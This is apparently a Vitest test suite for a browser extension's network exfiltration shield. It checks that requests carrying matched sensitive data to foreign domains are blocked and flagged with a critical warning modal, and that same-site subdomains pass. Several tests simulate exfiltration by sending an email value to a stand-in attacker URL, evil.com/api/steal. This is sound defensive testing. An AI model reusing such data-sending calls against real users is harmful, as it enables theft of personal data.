// @vitest-environment happy-dom
import { describe, it, expect, vi, beforeAll, beforeEach, afterEach } from 'vitest';
import { NetworkExfiltrationInterceptor } from '../../../src/interceptors/network-exfiltration.interceptor';
import { VaultScanner } from '../../../src/heuristics/vault-scanner';
import { UnifiedFrictionModal } from '../../../src/ui/unified-modal';
import { DebuggerOverlay } from '../../../src/ui/debugger-overlay';

vi.mock('../../../src/heuristics/vault-scanner');
vi.mock('../../../src/ui/unified-modal');
vi.mock('../../../src/ui/debugger-overlay');
vi.mock('../../../src/core/user-whitelist', () => ({
  UserWhitelistManager: {
    isDomainAllowedSync: vi.fn().mockReturnValue(false),
    allowDomain: vi.fn(),
  }
}));

describe('NetworkExfiltrationInterceptor (Phase 2: Network-Level Interception)', () => {
  let mockGetActiveContext: any;
  let mockGetDebugMode: any;

  beforeAll(() => {
    mockGetActiveContext = vi.fn().mockReturnValue(null);
    mockGetDebugMode = vi.fn().mockReturnValue(true);

    NetworkExfiltrationInterceptor.init({
      getActiveContext: mockGetActiveContext,
      getDebugMode: mockGetDebugMode,
    });
  });

  beforeEach(() => {
    vi.clearAllMocks();
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  const dispatchNetEvent = (url: string, body: string): boolean => {
    const event = new CustomEvent('SOVA_NET_REQ', {
      detail: { url, body },
      cancelable: true
    });
    window.dispatchEvent(event);
    return event.defaultPrevented;
  };

  it('should ignore requests without sensitive data', () => {
    vi.mocked(VaultScanner.scanTextSync).mockReturnValue({ triggers: [], matchedItems: [] });

    const wasPrevented = dispatchNetEvent('https://evil.com/api/steal', '{"data": "safe string"}');
    
    expect(wasPrevented).toBe(false);
    expect(UnifiedFrictionModal.show).not.toHaveBeenCalled();
  });

  it('should intercept stealth exfiltration and show modal when sensitive data is detected', () => {
    vi.mocked(VaultScanner.scanTextSync).mockReturnValue({
      triggers: [],
      matchedItems: [{
        id: 'email-1', category: 'CUSTOM', label: 'Email', realValue: 'secret@domain.com',
        decoyValue: '', keywords: [], createdAt: Date.now(),
      }],
    });

    const wasPrevented = dispatchNetEvent('https://evil.com/api/steal', '{"email": "secret@domain.com"}');
    
    // The event should be prevented
    expect(wasPrevented).toBe(true);
    
    // DebuggerOverlay should log it
    expect(DebuggerOverlay.log).toHaveBeenCalledWith(
      'S.O.V.A. NetShield',
      'Прихований витік даних на evil.com',
      '#EF4444'
    );

    // Modal should be shown with CRITICAL assessment
    expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    const modalArgs = vi.mocked(UnifiedFrictionModal.show).mock.calls[0][0];
    
    expect(modalArgs.type).toBe('form');
    expect(modalArgs.title).toBe('Прихований витік даних (NetShield)');
    expect(modalArgs.badgeLevel).toBe('CRITICAL');
    expect(modalArgs.assessment?.score).toBe(95);
    expect(modalArgs.contextValue).toBe('evil.com');
    expect(modalArgs.vaultMatches?.length).toBe(1);
  });

  it('should ignore requests to the same origin', () => {
    vi.mocked(VaultScanner.scanTextSync).mockReturnValue({
      triggers: [],
      matchedItems: [{
        id: 'email-1', category: 'CUSTOM', label: 'Email', realValue: 'secret@domain.com',
        decoyValue: '', keywords: [], createdAt: Date.now(),
      }],
    });

    // Assuming tests run in localhost or about:blank, let's use window.location.origin
    const localUrl = window.location.href + '/api/save';
    const wasPrevented = dispatchNetEvent(localUrl, '{"email": "secret@domain.com"}');
    
    // Since it's local, it shouldn't scan or prevent
    expect(wasPrevented).toBe(false);
    expect(VaultScanner.scanTextSync).not.toHaveBeenCalled();
    expect(UnifiedFrictionModal.show).not.toHaveBeenCalled();
  });

  it('should ignore legitimate same-site subdomains (api.example.com, auth.olx.ua)', () => {
    expect(NetworkExfiltrationInterceptor.isSameSite('api.example.com', 'example.com')).toBe(true);
    expect(NetworkExfiltrationInterceptor.isSameSite('auth.example.com', 'shop.example.com')).toBe(true);
    expect(NetworkExfiltrationInterceptor.isSameSite('api.olx.ua', 'olx.ua')).toBe(true);
    expect(NetworkExfiltrationInterceptor.isSameSite('auth.olx.ua', 'checkout.olx.ua')).toBe(true);
    expect(NetworkExfiltrationInterceptor.isSameSite('api.rozetka.com.ua', 'rozetka.com.ua')).toBe(true);
    expect(NetworkExfiltrationInterceptor.isSameSite('evil.com', 'example.com')).toBe(false);
    expect(NetworkExfiltrationInterceptor.isSameSite('phishing-olx.com', 'olx.ua')).toBe(false);
  });

  it('does not inject any inline <script> elements into the DOM during init()', () => {
    expect(document.querySelectorAll('script[data-sova="net-shield"]').length).toBe(0);
    expect(document.querySelectorAll('script').length).toBe(0);
  });

  it('defines MV3 MAIN-world document_start content script in entrypoints/net-shield.content.ts', async () => {
    const defineContentScriptMock = vi.fn((definition: any) => definition);
    vi.stubGlobal('defineContentScript', defineContentScriptMock);
    try {
      const mod = await import('../../../entrypoints/net-shield.content');
      expect(defineContentScriptMock).toHaveBeenCalledTimes(1);
      expect(mod.default).toMatchObject({
        matches: ['<all_urls>'],
        runAt: 'document_start',
        world: 'MAIN',
      });
      expect(typeof mod.default.main).toBe('function');
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('safely ignores malformed SOVA_NET_REQ events without throwing', () => {
    const nullDetailEvent = new CustomEvent('SOVA_NET_REQ', {
      detail: null,
      cancelable: true,
    });
    expect(() => window.dispatchEvent(nullDetailEvent)).not.toThrow();
    expect(nullDetailEvent.defaultPrevented).toBe(false);
    expect(UnifiedFrictionModal.show).not.toHaveBeenCalled();

    const invalidUrlEvent = new CustomEvent('SOVA_NET_REQ', {
      detail: { url: 12345, body: 'secret' },
      cancelable: true,
    });
    expect(() => window.dispatchEvent(invalidUrlEvent)).not.toThrow();
    expect(invalidUrlEvent.defaultPrevented).toBe(false);
  });
});
